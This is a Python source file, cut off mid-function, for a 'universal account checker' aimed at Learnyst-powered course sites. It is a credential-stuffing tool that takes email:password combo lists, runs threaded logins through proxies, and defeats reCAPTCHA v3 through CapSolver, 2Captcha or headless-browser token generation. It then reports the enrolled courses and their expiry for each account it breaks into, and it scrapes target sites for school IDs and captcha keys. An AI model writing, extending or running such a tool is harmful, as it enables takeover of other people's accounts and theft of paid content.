#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Learnyst universal account checker (Python 3, stdlib only — no pip deps).
Works with ANY Learnyst-powered site. Returns enrollment expiry + expired flag.
"""

import argparse
import json
import random
import re
import ssl
import string
import sys
import threading
import time
import queue
import uuid
import urllib.request
import urllib.error
import urllib.parse

API = "https://apig.learnyst.com/learn"

SITE_URL = "https://courses.algocamp.io/"
SITE_KEY = "6LdfQaYpAAAAAGqdrV_3f_S2N08Vx8U82eavQHFj"
SITE_ACTION = "validate_captcha"
MIN_SCORE = 0.3

BASE_HEADERS = {
    "host": "apig.learnyst.com",
    "sec-ch-ua-platform": '"Android"',
    "sec-ch-ua": '"Chromium";v="154", "Android WebView";v="154", "Not A(Brand";v="99"',
    "sec-ch-ua-mobile": "?1",
    "x-lyst-rls": "prod",
    "user-agent": ("Mozilla/5.0 (Linux; Android 16; V2334 Build/BP2A.250605.031.A3) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.8037.0 Safari/537.36"),
    "accept": "application/graphql-response+json,application/json;q=0.9",
    "content-type": "application/json",
    "x-requested-with": "mark.via.gp",
    "accept-language": "en-US,en;q=0.9",
}


def base_headers(origin=None, referer=None):
    h = dict(BASE_HEADERS)
    if origin:
        h["origin"] = origin
    if referer:
        h["referer"] = referer
    return h


LOGIN_QUERY = """mutation Login($input: LoginInput!) {
  login(input: $input) {
    adminPermissionDetails contentVersion createdAt customDomain defaultCoursesEnrolled
    dob domain email emailReason emailStatus emailVerificationType exchangeToken id
    isAffiliate isAlreadyEnrolledToProduct isDiscussionEnabled isEmailConfirmed
    isMobVerified isMobileSubscribed isNewSignup isNewsletterSubscribed isNotebookEnabled
    isOtpVerified isPirateUser isScheduledTestEnabled isValidEmail leaderboard lystDomain
    mobile name otpRegion pan planActivatedAt preferredLanguageId profile
    profileBuilderConfig profilePhoto redirectionUrl schoolCdnPath schoolCreatedAt
    schoolCurrency schoolFavIcon schoolId schoolLogo schoolName schoolTheme schoolType
    segment segmentPath serverTime signInCount signupState signupType skipCount
    subscriptionId token userType username whiteLabled wmarkMsg wmarkStatus
    consentDetails __typename
  }
}"""


def build_products_query(school_id, ids):
    if ids:
        ids_str = ",".join(str(i) for i in ids)
        args = ('schoolId: "%s"\n    ids: [%s]\n    inAppOnly: false\n    deviceType: 4'
                % (school_id, ids_str))
    else:
        args = ('schoolId: "%s"\n    inAppOnly: false\n    deviceType: 4' % school_id)
    return """query ListProducts {
  listLearnerProducts(
    %s
  ) {
    nodes {
      id
      title
      courseType
      lessonCount
      coursesCount
      shortDescription
      status
      __typename
    }
    totalCount
    __typename
  }
}""" % args


def make_ssl_context(verify):
    if verify:
        return ssl.create_default_context()
    return ssl._create_unverified_context()


def http_post_json(url, headers, payload, proxy=None, timeout=30, verify=True):
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    ctx = make_ssl_context(verify)
    try:
        if proxy:
            handlers = [
                urllib.request.ProxyHandler({"http": proxy, "https": proxy}),
                urllib.request.HTTPSHandler(context=ctx),
            ]
            opener = urllib.request.build_opener(*handlers)
            resp = opener.open(req, timeout=timeout)
        else:
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        with resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, body
    except Exception as e:
        return None, repr(e)


def http_get(url, proxy=None, timeout=30, verify=True):
    req = urllib.request.Request(url, headers={"user-agent": BASE_HEADERS["user-agent"]})
    ctx = make_ssl_context(verify)
    try:
        if proxy:
            handlers = [
                urllib.request.ProxyHandler({"http": proxy, "https": proxy}),
                urllib.request.HTTPSHandler(context=ctx),
            ]
            opener = urllib.request.build_opener(*handlers)
            resp = opener.open(req, timeout=timeout)
        else:
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        with resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, body
    except Exception as e:
        return None, repr(e)


def parse_json(text):
    try:
        return json.loads(text)
    except Exception:
        return None


def gql_error_message(data):
    if not isinstance(data, dict):
        return ""
    errs = data.get("errors") or []
    msgs = []
    for e in errs:
        if isinstance(e, dict):
            m = e.get("message")
            ext = e.get("extensions") or {}
            code = ext.get("code") or ext.get("errorCode") or ""
            if code:
                msgs.append("%s (code=%s)" % (m, code))
            elif m:
                msgs.append(str(m))
        else:
            msgs.append(str(e))
    return " | ".join(msgs)


def random_rtoken(length=2000):
    chars = string.ascii_letters + string.digits + "-_"
    return "".join(random.choices(chars, k=length))


# ---------------------------------------------------------------------------
# reCAPTCHA v3 solvers
# ---------------------------------------------------------------------------

def solve_capsolver(api_key, site_url, site_key, action, proxy=None, timeout=180, verify=True):
    headers = {"content-type": "application/json"}
    task = {
        "type": "ReCaptchaV3TaskProxyLess",
        "websiteURL": site_url,
        "websiteKey": site_key,
        "pageAction": action,
        "minScore": MIN_SCORE,
    }
    status, text = http_post_json(
        "https://api.capsolver.com/createTask", headers,
        {"clientKey": api_key, "task": task}, proxy, 30, verify)
    data = parse_json(text)
    if data is None:
        return None, "capsolver createTask bad response: %s" % (text or "")[:160]
    if data.get("errorId") not in (0, "0", None) or not data.get("taskId"):
        return None, "capsolver createTask error: %s" % (data.get("errorDescription") or json.dumps(data)[:160])
    task_id = data["taskId"]

    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(3)
        status, text = http_post_json(
            "https://api.capsolver.com/getTaskResult", headers,
            {"clientKey": api_key, "taskId": task_id}, proxy, 30, verify)
        r = parse_json(text)
        if r is None:
            continue
        if r.get("errorId") not in (0, "0", None):
            return None, "capsolver getTaskResult error: %s" % (r.get("errorDescription") or json.dumps(r)[:160])
        if r.get("status") == "ready":
            sol = r.get("solution") or {}
            token = sol.get("gRecaptchaResponse") or sol.get("token")
            if token:
                return token, None
            return None, "capsolver ready but no token: %s" % json.dumps(r)[:200]
        if r.get("status") == "failed":
            return None, "capsolver task failed: %s" % json.dumps(r)[:200]
    return None, "capsolver timeout after %ss" % timeout


def solve_twocaptcha(api_key, site_url, site_key, action, proxy=None, timeout=180, verify=True):
    qs = urllib.parse.urlencode({
        "key": api_key,
        "method": "userrecaptcha",
        "version": "v3",
        "googlekey": site_key,
        "pageurl": site_url,
        "action": action,
        "min_score": MIN_SCORE,
        "json": 1,
    })
    status, text = http_get("https://2captcha.com/in.php?" + qs, proxy, 30, verify)
    data = parse_json(text)
    if data is None:
        return None, "2captcha in.php bad response: %s" % (text or "")[:160]
    if data.get("status") != 1:
        return None, "2captcha in.php error: %s" % (data.get("request") or json.dumps(data)[:160])
    cap_id = data.get("request")

    deadline = time.time() + timeout
    while time.time() < deadline:
        time.sleep(5)
        qs2 = urllib.parse.urlencode({"key": api_key, "action": "get", "id": cap_id, "json": 1})
        status, text = http_get("https://2captcha.com/res.php?" + qs2, proxy, 30, verify)
        r = parse_json(text)
        if r is None:
            continue
        if r.get("status") == 1:
            return r.get("request") or None, None
        req = r.get("request") or ""
        if req and "CAPCHA_NOT_READY" not in req and "NOT_READY" not in req:
            return None, "2captcha res.php error: %s" % req
    return None, "2captcha timeout after %ss" % timeout


def solve_browser(site_url, site_key, action, headless=True, timeout=60, proxy=None):
    try:
        from playwright.sync_api import sync_playwright  # type: ignore
    except Exception:
        return None, "playwright not installed. Run: pip install playwright && python3 -m playwright install chromium"

    launch_kwargs = {"headless": headless, "args": ["--no-sandbox"]}
    if proxy:
        launch_kwargs["proxy"] = {"server": proxy}
    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(**launch_kwargs)
            try:
                page = browser.new_page()
                page.goto(site_url, wait_until="networkidle", timeout=timeout * 1000)
                try:
                    page.wait_for_load_state("networkidle", timeout=10000)
                except Exception:
                    pass

                last_err = None
                for attempt in range(3):
                    try:
                        page.evaluate(
                            """(key) => {
                                if (!window.grecaptcha) {
                                    const s = document.createElement('script');
                                    s.src = 'https://www.google.com/recaptcha/api.js?render=' + key;
                                    s.async = true;
                                    document.head.appendChild(s);
                                }
                            }""",
                            site_key,
                        )
                        page.wait_for_function(
                            "typeof grecaptcha !== 'undefined' && typeof grecaptcha.execute === 'function'",
                            timeout=15000,
                        )
                        token = page.evaluate(
                            """(args) => new Promise((resolve, reject) => {
                                try {
                                    grecaptcha.ready(() => {
                                        grecaptcha.execute(args.key, {action: args.action})
                                            .then(resolve).catch(reject);
                                    });
                                } catch (e) { reject(e); }
                            })""",
                            {"key": site_key, "action": action},
                        )
                        if token:
                            return token, None
                        last_err = "browser returned empty recaptcha token"
                    except Exception as e:
                        last_err = repr(e)
                        try:
                            page.wait_for_load_state("networkidle", timeout=10000)
                        except Exception:
                            pass
                        time.sleep(1)
                        continue
                return None, "browser solve error: %r" % last_err
            finally:
                browser.close()
    except Exception as e:
        return None, "browser solve error: %r" % e


def solve_webkit(site_url, site_key, action, timeout=90):
    import os
    import shutil
    import socket
    import subprocess

    xvfb_bin = shutil.which("Xvfb")
    wd_bin = shutil.which("WebKitWebDriver")
    if not xvfb_bin or not wd_bin:
        return None, "webkit mode needs Xvfb + WebKitWebDriver (Linux: apt install xvfb webkit2gtk-driver)"

    port = 4444
    px = subprocess.Popen([xvfb_bin, ":99", "-screen", "0", "1280x800x24"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(2)
    env = dict(os.environ)
    env["DISPLAY"] = ":99"
    pw = subprocess.Popen([wd_bin, "--port=%d" % port],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=env)
    base = "http://127.0.0.1:%d" % port
    try:
        for _ in range(30):
            try:
                s = socket.create_connection(("127.0.0.1", port), timeout=2)
                s.close()
                break
            except Exception:
                time.sleep(1)

        def wpost(path, obj):
            data = json.dumps(obj).encode("utf-8")
            req = urllib.request.Request(base + path, data=data,
                                         headers={"Content-Type": "application/json"},
                                         method="POST")
            with urllib.request.urlopen(req, timeout=timeout) as r:
                return json.loads(r.read().decode("utf-8", "replace"))

        resp = wpost("/session", {"capabilities": {"alwaysMatch": {"browserName": "MiniBrowser"}}})
        sid = resp["value"]["sessionId"]
        try:
            wpost("/session/%s/timeouts" % sid,
                  {"script": 60000, "pageLoad": 120000, "implicit": 1000})
            wpost("/session/%s/url" % sid, {"url": site_url + "login"})
            time.sleep(6)
            script = r"""
var done = arguments[arguments.length - 1];
var key = arguments[0];
var action = arguments[1];
function ensure() {
  if (!window.grecaptcha) {
    var s = document.createElement('script');
    s.src = 'https://www.google.com/recaptcha/api.js?render=' + key;
    s.async = true;
    document.head.appendChild(s);
  }
}
function tryExec() {
  if (window.grecaptcha && typeof grecaptcha.execute === 'function') {
    try {
      grecaptcha.ready(function () {
        grecaptcha.execute(key, {action: action}).then(function (t) {
          done(String(t));
        }).catch(function (e) { done('ERR:' + String(e)); });
      });
    } catch (e) { done('ERR:' + String(e)); }
  } else {
    setTimeout(tryExec, 500);
  }
}
ensure();
tryExec();
"""
            out = wpost("/session/%s/execute/async" % sid,
                        {"script": script, "args": [site_key, action]})
            val = out.get("value")
            if isinstance(val, str) and val and not val.startswith("ERR:"):
                return val, None
            return None, "webkit token error: %s" % json.dumps(val)[:200]
        finally:
            req = urllib.request.Request(base + "/session/%s" % sid, method="DELETE")
            try:
                urllib.request.urlopen(req, timeout=15)
            except Exception:
                pass
    except Exception as e:
        return None, "webkit error: %r" % e
    finally:
        pw.terminate()
        px.terminate()


# ---------------------------------------------------------------------------
# Learnyst API calls
# ---------------------------------------------------------------------------

def do_login(email, password, school_id, rtoken, device_id, proxy, timeout, verify=True,
             origin=None, referer=None):
    headers = base_headers(origin, referer)
    variables = {
        "input": {
            "password": password,
            "schoolId": school_id,
            "loginType": 1,
            "deviceId": device_id,
            "deviceType": 4,
            "isUnprotectedDesktopApp": False,
            "rtoken": rtoken,
            "isFromCustomDomain": True,
            "email": email,
            "preferredLanguageId": 1,
        }
    }
    payload = {
        "operationName": "Login",
        "variables": variables,
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": LOGIN_QUERY,
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None:
        return {"ok": False,
                "reason": "non-JSON response (http=%s): %s" % (status, (text or "")[:200]),
                "token": None, "info": None}
    if data.get("errors"):
        return {"ok": False, "reason": gql_error_message(data) or "unknown GraphQL error",
                "token": None, "info": None}
    login = (data.get("data") or {}).get("login")
    if not isinstance(login, dict):
        return {"ok": False, "reason": "login returned null/unexpected: %s" % json.dumps(data)[:200],
                "token": None, "info": None}
    token = login.get("token")
    if not token:
        reason = login.get("emailReason") or login.get("wmarkMsg") or "empty token"
        return {"ok": False, "reason": reason, "token": None, "info": login}
    return {"ok": True, "reason": "", "token": token, "info": login}


# ── expiry-aware enrollments ──────────────────────────────────────────────

_expiry_lock = threading.Lock()
_expiry_fields = {}
_EXPIRY_CANDIDATES = [
    "expiryDate", "validUntil", "validTill", "expiresAt",
    "expiresOn", "endDate", "expiry",
]


def _build_enrollments_query(school_id, extra_field=None):
    fields = ["productId", "activationType", "examDate"]
    if extra_field:
        fields.append(extra_field)
    fields_str = "\n      ".join(fields)
    return """query ListLearnerEntitlement {
  listLearnerEnrollments(schoolId: "%s") {
    nodes {
      %s
    }
  }
}""" % (school_id, fields_str)


def _query_enrollments(token, school_id, proxy, timeout, verify, origin, referer,
                       extra_field=None):
    headers = base_headers(origin, referer)
    headers["authorization"] = "Bearer " + token
    payload = {
        "operationName": "ListLearnerEntitlement",
        "variables": {},
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": _build_enrollments_query(school_id, extra_field),
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None:
        return None, "no json"
    if data.get("errors"):
        return None, gql_error_message(data) or "unknown error"
    nodes = ((data.get("data") or {}).get("listLearnerEnrollments") or {}).get("nodes") or []
    return [n for n in nodes if isinstance(n, dict)], None


def _resolve_expiry_field(token, school_id, proxy, timeout, verify, origin, referer):
    with _expiry_lock:
        if school_id in _expiry_fields:
            return _expiry_fields[school_id]

    # baseline: query WITHOUT any expiry field first
    baseline_nodes, baseline_err = _query_enrollments(
        token, school_id, proxy, timeout, verify, origin, referer, None)
    if baseline_err or not baseline_nodes:
        with _expiry_lock:
            _expiry_fields[school_id] = ""
        return ""

    baseline_count = len(baseline_nodes)
    chosen = ""
    for cand in _EXPIRY_CANDIDATES:
        nodes, err = _query_enrollments(token, school_id, proxy, timeout, verify,
                                        origin, referer, cand)
        if err is not None:
            low = err.lower()
            if ("cannot query field" in low or "unknown field" in low
                    or "unknown argument" in low):
                continue
            break
        if nodes is not None and len(nodes) >= baseline_count:
            chosen = cand
            break

    with _expiry_lock:
        _expiry_fields[school_id] = chosen
    return chosen


def do_enrollments(token, school_id, proxy, timeout, verify=True,
                   origin=None, referer=None):
    field = _resolve_expiry_field(token, school_id, proxy, timeout, verify, origin, referer)
    nodes, err = _query_enrollments(token, school_id, proxy, timeout, verify,
                                    origin, referer, field or None)
    if err:
        nodes, err = _query_enrollments(token, school_id, proxy, timeout, verify,
                                        origin, referer, None)
        if err:
            return []
        return nodes or []
    return nodes or []


def do_products(token, school_id, ids, proxy, timeout, verify=True,
                origin=None, referer=None):
    headers = base_headers(origin, referer)
    headers["authorization"] = "Bearer " + token
    payload = {
        "operationName": "ListProducts",
        "variables": {},
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": build_products_query(school_id, ids),
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    if data is None or data.get("errors"):
        return []
    nodes = ((data.get("data") or {}).get("listLearnerProducts") or {}).get("nodes") or []
    out = []
    for n in nodes:
        if isinstance(n, dict):
            t = n.get("title")
            pid = n.get("id")
            if t:
                out.append({"id": str(pid) if pid is not None else "",
                            "title": str(t).strip()})
    return out


def _is_expired(expiry_str):
    if not expiry_str:
        return False
    s = str(expiry_str).strip()
    if not s:
        return False
    try:
        from datetime import datetime, timezone
        iso = s.replace("Z", "+00:00")
        try:
            dt = datetime.fromisoformat(iso)
            if dt.tzinfo is None:
                dt = dt.replace(tzinfo=timezone.utc)
            return dt < datetime.now(timezone.utc)
        except Exception:
            pass
        for fmt in ("%Y-%m-%d", "%d-%m-%Y", "%d/%m/%Y", "%Y/%m/%d",
                    "%B %d, %Y", "%b %d, %Y", "%d %b %Y", "%d %B %Y"):
            try:
                dt = datetime.strptime(s[:20].strip(), fmt)
                return dt < datetime.now()
            except Exception:
                continue
    except Exception:
        pass
    return False


def do_enrolled_courses_detailed(token, school_id, proxy, timeout, verify=True,
                                 origin=None, referer=None):
    enrolls = do_enrollments(token, school_id, proxy, timeout, verify, origin, referer)
    product_ids = []
    for n in enrolls:
        pid = str(n.get("productId") or "").strip()
        if pid.isdigit():
            product_ids.append(int(pid))
    if not product_ids:
        return []
    products = do_products(token, school_id, product_ids, proxy, timeout, verify,
                           origin, referer)
    id_to_title = {p["id"]: p["title"] for p in products}
    field = _resolve_expiry_field(token, school_id, proxy, timeout, verify, origin, referer)
    out = []
    for n in enrolls:
        pid = str(n.get("productId") or "").strip()
        title = id_to_title.get(pid, "Unknown Batch")
        expiry = None
        if field and n.get(field):
            expiry = n.get(field)
        if expiry is None:
            for cand in _EXPIRY_CANDIDATES:
                if n.get(cand):
                    expiry = n.get(cand)
                    break
        out.append({
            "productId": pid,
            "title": title,
            "expiry": str(expiry) if expiry else None,
            "expired": _is_expired(expiry) if expiry else False,
        })
    return out


def do_enrolled_courses(token, school_id, proxy, timeout, verify=True,
                        origin=None, referer=None):
    detailed = do_enrolled_courses_detailed(token, school_id, proxy, timeout,
                                            verify, origin, referer)
    titles = [d["title"] for d in detailed]
    return titles, detailed


def enrolled_debug(token, school_id, proxy, timeout, verify=True, origin=None, referer=None):
    """Verbose enrollment lookup — for /test debug."""
    nodes_none, err_none = _query_enrollments(token, school_id, proxy, timeout,
                                              verify, origin, referer, None)

    field = _resolve_expiry_field(token, school_id, proxy, timeout, verify,
                                  origin, referer)

    nodes, err = _query_enrollments(token, school_id, proxy, timeout, verify,
                                    origin, referer, field or None)
    if err and not field:
        return {"nodes": [], "err": err or err_none,
                "field": field, "note": "all enrollment queries failed"}

    nodes = nodes or []
    product_ids = []
    for n in nodes:
        pid = str(n.get("productId") or "").strip()
        if pid.isdigit():
            product_ids.append(int(pid))

    if not product_ids:
        return {"nodes": nodes, "err": None, "field": field,
                "product_ids": [], "products": [], "products_err": None,
                "note": "enrollment nodes have no numeric productId",
                "baseline_count": len(nodes_none or []),
                "baseline_err": err_none}

    headers = base_headers(origin, referer)
    headers["authorization"] = "Bearer " + token
    payload = {
        "operationName": "ListProducts",
        "variables": {},
        "extensions": {"clientLibrary": {"name": "@apollo/client", "version": "4.0.4"}},
        "query": build_products_query(school_id, product_ids),
    }
    status, text = http_post_json(API, headers, payload, proxy, timeout, verify)
    data = parse_json(text)
    products = []
    products_err = None
    if data is None:
        products_err = "no json: %s" % (text or "")[:160]
    elif data.get("errors"):
        products_err = gql_error_message(data)
    else:
        pnodes = ((data.get("data") or {}).get("listLearnerProducts") or {}).get("nodes") or []
        products = [{"id": str(n.get("id")), "title": str(n.get("title") or "")}
                    for n in pnodes if isinstance(n, dict)]

    return {"nodes": nodes, "err": None, "field": field,
            "product_ids": product_ids, "products": products,
            "products_err": products_err,
            "baseline_count": len(nodes_none or []),
            "baseline_err": err_none}


def parse_combo(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if ":" in line:
        email, password = line.split(":", 1)
        email = email.strip()
        password = password.strip()
        if email:
            return email, password
    return None


# ---------------------------------------------------------------------------
# UNIVERSAL site discovery
# ---------------------------------------------------------------------------

_RECAPTCHA_KEY_RE = re.compile(r'(?:render=|siteKey["\']?\s*[:=]\s*["\']?)(6L[A-Za-z0-9_-]{30,})')
_SCHOOL_ID_PATTERNS = [
    re.compile(r'websites/(\d+)', re.I),
    re.compile(r'schoolId["\']?\s*[:=]\s*["\']?(\d{2,})', re.I),
    re.compile(r'"schoolId"\s*:\s*"?(\d{2,})"?', re.I),
    re.compile(r'school_id["\']?\s*[:=]\s*["\']?(\d{2,})', re.I),
    re.compile(r'data-school-id=["\'](\d{2,})', re.I),
    re.compile(r'"schoolId"\s*:\s*(\d{2,})', re.I),
    re.compile(r'learnyst[^"\']{0,80}schoolId["\']?\s*[:=]\s*["\']?(\d+)', re.I),
]

_LEARNYST_MARKERS = (
    "apig.learnyst.com",
    "edge-cdn.learnyst.com",
    "learnyst.com",
    "x-lyst-rls",
    "listLearnerProducts",
    "listLearnerEnrollments",
    "learnyst-apps",
    "fast-checkout-wrapper",
    "learnyst",
)


def _is_learnyst(text, url=""):
    blob = ((text or "") + " " + (url or "")).lower()
    return any(m in blob for m in _LEARNYST_MARKERS)


def _extract_school_id(text):
    if not text:
        return None
    for pat in _SCHOOL_ID_PATTERNS:
        for m in pat.finditer(text):
            sid = m.group(1)
            if sid and sid != "0" and sid.lstrip("0"):
                return sid
    return None


def _extract_site_key(text):
    if not text:
        return None
    m = _RECAPTCHA_KEY_RE.search(text)
    if m:
        return m.group(1)
    m = re.search(r'\b(6L[A-Za-z0-9_-]{30,})\b', text)
    return m.group(1) if m else None


def _extract_action(text):
    if not text:
        return None
    m = re.search(r'action\s*:\s*["\']([a-zA-Z0-9_]+)["\']', text)
    if m:
        return m.group(1)
    m = re.search(r'["\']pageAction["\']\s*:\s*["\']([a-zA-Z0-9_]+)["\']', text)
    return m.group(1) if m else None


def _iter_next_data(html):
    m = re.search(r'<script[^>]+id="__NEXT_DATA__"[^>]*>(.*?)</script>', html or "", re.S | re.I)
    if m:
        try:
            return json.loads(m.group(1))
        except Exception:
            return None
    return None


def _deep_find_school_id(obj):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k.lower() in ("schoolid", "school_id") and isinstance(v, (str, int)):
                s = str(v)
                if s and s != "0":
                    return s
            r = _deep_find_school_id(v)
            if r:
                return r
    elif isinstance(obj, list):
        for i in obj:
            r = _deep_find_school_id(i)
            if r:
                return r
    return None


def discover_site(url, timeout=30, verify=True):
    base = url.rstrip("/")
    school_id = site_key = action = version = None
    htmls = []
    learnyst_seen = _is_learnyst("", base)

    for path in ("/login", "/", "/signin", "/sign-in"):
        st, html = http_get(base + path, timeout=timeout, verify=verify)
        if st is None or not html:
            continue
        htmls.append(html)
        if _is_learnyst(html, base):
            learnyst_seen = True
        if not school_id:
            school_id = _extract_school_id(html)
        if not school_id:
            nd = _iter_next_data(html)
            if nd:
                school_id = _deep_find_school_id(nd)
        if not site_key:
            site_key = _extract_site_key(html)
        if not action:
            action = _extract_action(html)
        m = re.search(r'next-js/v([0-9][0-9.]*)/', html)
        if m and not version:
            version = m.group(1)
        if school_id and site_key and learnyst_seen:
            break

    if not htmls:
        return {"error": "could not fetch any login/home page for %s" % base}

    script_srcs = []
    inline_scripts = []
    for html in htmls:
        script_srcs += re.findall(r'<script[^>]+src=["\']([^"\']+)["\']', html)
        inline_scripts += re.findall(r'<script(?![^>]*src=)[^>]*>(.*?)</script>', html, re.S | re.I)

    if version:
        script_srcs.insert(
            0,
            "https://edge-cdn.learnyst.com/learnyst-apps/bodhi/prod/"
            "next-js/v%s/widgets/assets/fast-checkout-wrapper.js" % version,
        )

    for js in inline_scripts:
        if _is_learnyst(js, base):
            learnyst_seen = True
        if not school_id:
            school_id = _extract_school_id(js)
        if not site_key:
            site_key = _extract_site_key(js)
        if not action:
            action = _extract_action(js)
        if school_id and site_key and action:
            break

    seen = set()
    fetched = 0
    for src in script_srcs:
        if not src or src in seen:
            continue
        seen.add(src)
        if fetched >= 15:
            break
        if src.startswith("//"):
            src = "https:" + src
        elif src.startswith("/"):
            src = base + src
        if _is_learnyst("", src):
            learnyst_seen = True
        if "google.com/recaptcha" in src:
            continue
        st, js = http_get(src, timeout=timeout, verify=verify)
        fetched += 1
        if not st or not js:
            continue
        if _is_learnyst(js, src):
            learnyst_seen = True
        if not site_key:
            site_key = _extract_site_key(js)
        if not action:
            action = _extract_action(js)
        if not school_id:
            school_id = _extract_school_id(js)
        if school_id and site_key and action:
            break

    if not learnyst_seen and not school_id:
        return {"error": "not a Learnyst site (no Learnyst fingerprint or schoolId found)"}

    if not site_key:
        site_key = SITE_KEY
    if not action:
        action = SITE_ACTION

    return {
        "url": base,
        "school_id": school_id,
        "version": version,
        "site_key": site_key,
        "action": action,
        "is_learnyst": True,
    }


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(description="Learnyst universal email:pass checker")
    ap.add_argument("combos", nargs="*", help="email:password pairs passed directly")
    ap.add_argument("-f", "--file", help="file with email:password combos")
    ap.add_argument("--school-id", default=None, help="school id")
    ap.add_argument("--ids", default="all", help="comma separated product ids")
    ap.add_argument("--rtoken", default=None, help="fixed rtoken; 'empty' = empty")
    ap.add_argument("--rtoken-len", type=int, default=2000)
    ap.add_argument("--captcha-service",
                    choices=["capsolver", "twocaptcha", "browser", "webkit"], default=None)
    ap.add_argument("--captcha-key", default=None)
    ap.add_argument("--browser-headful", action="store_true")
    ap.add_argument("--captcha-timeout", type=int, default=180)
    ap.add_argument("--site-url", default=None)
    ap.add_argument("--site-key", default=None)
    ap.add_argument("--action", default=None)
    ap.add_argument("--origin", default=None)
    ap.add_argument("--referer", default=None)
    ap.add_argument("--discover", default=None, metavar="URL")
    ap.add_argument("-t", "--threads", type=int, default=5)
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--timeout", type=int, default=30)
    ap.add_argument("--verify", action="store_true")
    ap.add_argument("--show-bad", action="store_true")
    args = ap.parse_args()

    if args.discover:
        info = discover_site(args.discover, args.timeout, args.verify)
        if info.get("error"):
            sys.stderr.write("discover error: %s\n" % info["error"])
            sys.exit(1)
        print("Discovered for %s" % info["url"])
        print("  school-id : %s" % (info.get("school_id") or "NOT FOUND"))
        print("  widget ver: %s" % (info.get("version") or "unknown"))
        print("  site-key  : %s" % (info.get("site_key") or "NOT FOUND"))
        print("  action    : %s" % info.get("action"))
        sys.exit(0)

    _site = (args.site_url or SITE_URL).rstrip("/")
    origin = args.origin if args.origin else _site
    referer = args.referer if args.referer else _site + "/"
    args.site_url = _site + "/"

    ids = []
    if args.ids.strip().lower() not in ("", "all", "none"):
        for part in args.ids.split(","):
            part = part.strip()
            if part.isdigit():
                ids.append(int(part))

    rtoken_mode = "auto"
    fixed_rtoken = None
    if args.captcha_service:
        if args.captcha_service in ("capsolver", "twocaptcha") and not args.captcha_key:
            sys.stderr.write("error: --captcha-service %s needs --captcha-key\n" % args.captcha_service)
            sys.exit(1)
        rtoken_mode = args.captcha_service
    elif args.rtoken is not None and args.rtoken.strip().lower() == "empty":
        rtoken_mode = "empty"
        fixed_rtoken = ""
    elif args.rtoken is not None:
        rtoken_mode = "fixed"
        fixed_rtoken = args.rtoken
    else:
        import shutil
        if shutil.which("Xvfb") and shutil.which("WebKitWebDriver"):
            rtoken_mode = "webkit"
        else:
            try:
                import playwright  # noqa: F401
                rtoken_mode = "browser"
            except ImportError:
                rtoken_mode = None
        if rtoken_mode is None:
            sys.stderr.write("free captcha needs playwright or webkit\n")
            sys.exit(1)

    if rtoken_mode == "browser":
        try:
            import playwright  # noqa: F401
        except ImportError:
            sys.stderr.write("browser mode needs playwright\n")
            sys.exit(1)
    if rtoken_mode == "webkit":
        import shutil
        if not (shutil.which("Xvfb") and shutil.which("WebKitWebDriver")):
            sys.stderr.write("webkit mode needs Xvfb + WebKitWebDriver\n")
            sys.exit(1)
    if rtoken_mode in ("browser", "webkit") and args.threads > 1:
        args.threads = 1

    need_discover = args.school_id is None or (
        rtoken_mode in ("capsolver", "twocaptcha", "browser", "webkit")
        and (args.site_key is None or args.action is None)
    )
    if need_discover:
        info = discover_site(_site, args.timeout, args.verify)
        if info.get("error"):
            if args.school_id is None:
                sys.stderr.write("auto-discover failed: %s\n" % info["error"])
                sys.exit(1)
        else:
            if args.school_id is None and info.get("school_id"):
                args.school_id = info["school_id"]
            if args.site_key is None and info.get("site_key"):
                args.site_key = info["site_key"]
            if args.action is None and info.get("action"):
                args.action = info["action"]

    if not args.school_id:
        sys.stderr.write("error: school-id missing\n")
        sys.exit(1)
    if rtoken_mode in ("capsolver", "twocaptcha", "browser", "webkit"):
        if not args.site_key:
            sys.stderr.write("error: site-key missing\n")
            sys.exit(1)
        args.action = args.action or SITE_ACTION

    combos, seen = [], set()
    for c in args.combos:
        p = parse_combo(c)
        if p and p not in seen:
            seen.add(p)
            combos.append(p)
    if args.file:
        try:
            with open(args.file, "r", encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    p = parse_combo(line)
                    if p and p not in seen:
                        seen.add(p)
                        combos.append(p)
        except OSError as e:
            sys.stderr.write("cannot read file: %s\n" % e)
            sys.exit(1)
    if not combos and not sys.stdin.isatty():
        for line in sys.stdin:
            p = parse_combo(line)
            if p and p not in seen:
                seen.add(p)
                combos.append(p)
    if not combos:
        ap.print_help()
        sys.exit(1)

    print("Loaded %d combo(s) | school=%s | threads=%d | site=%s"
          % (len(combos), args.school_id, args.threads, _site))

    q = queue.Queue()
    for c in combos:
        q.put(c)
    lock = threading.Lock()
    stats = {"hit": 0, "bad": 0}

    def out(s):
        with lock:
            print(s, flush=True)

    def fetch_rtoken():
        if rtoken_mode == "empty":
            return "", None
        if rtoken_mode == "fixed":
            return fixed_rtoken, None
        if rtoken_mode == "capsolver":
            return solve_capsolver(args.captcha_key, args.site_url, args.site_key,
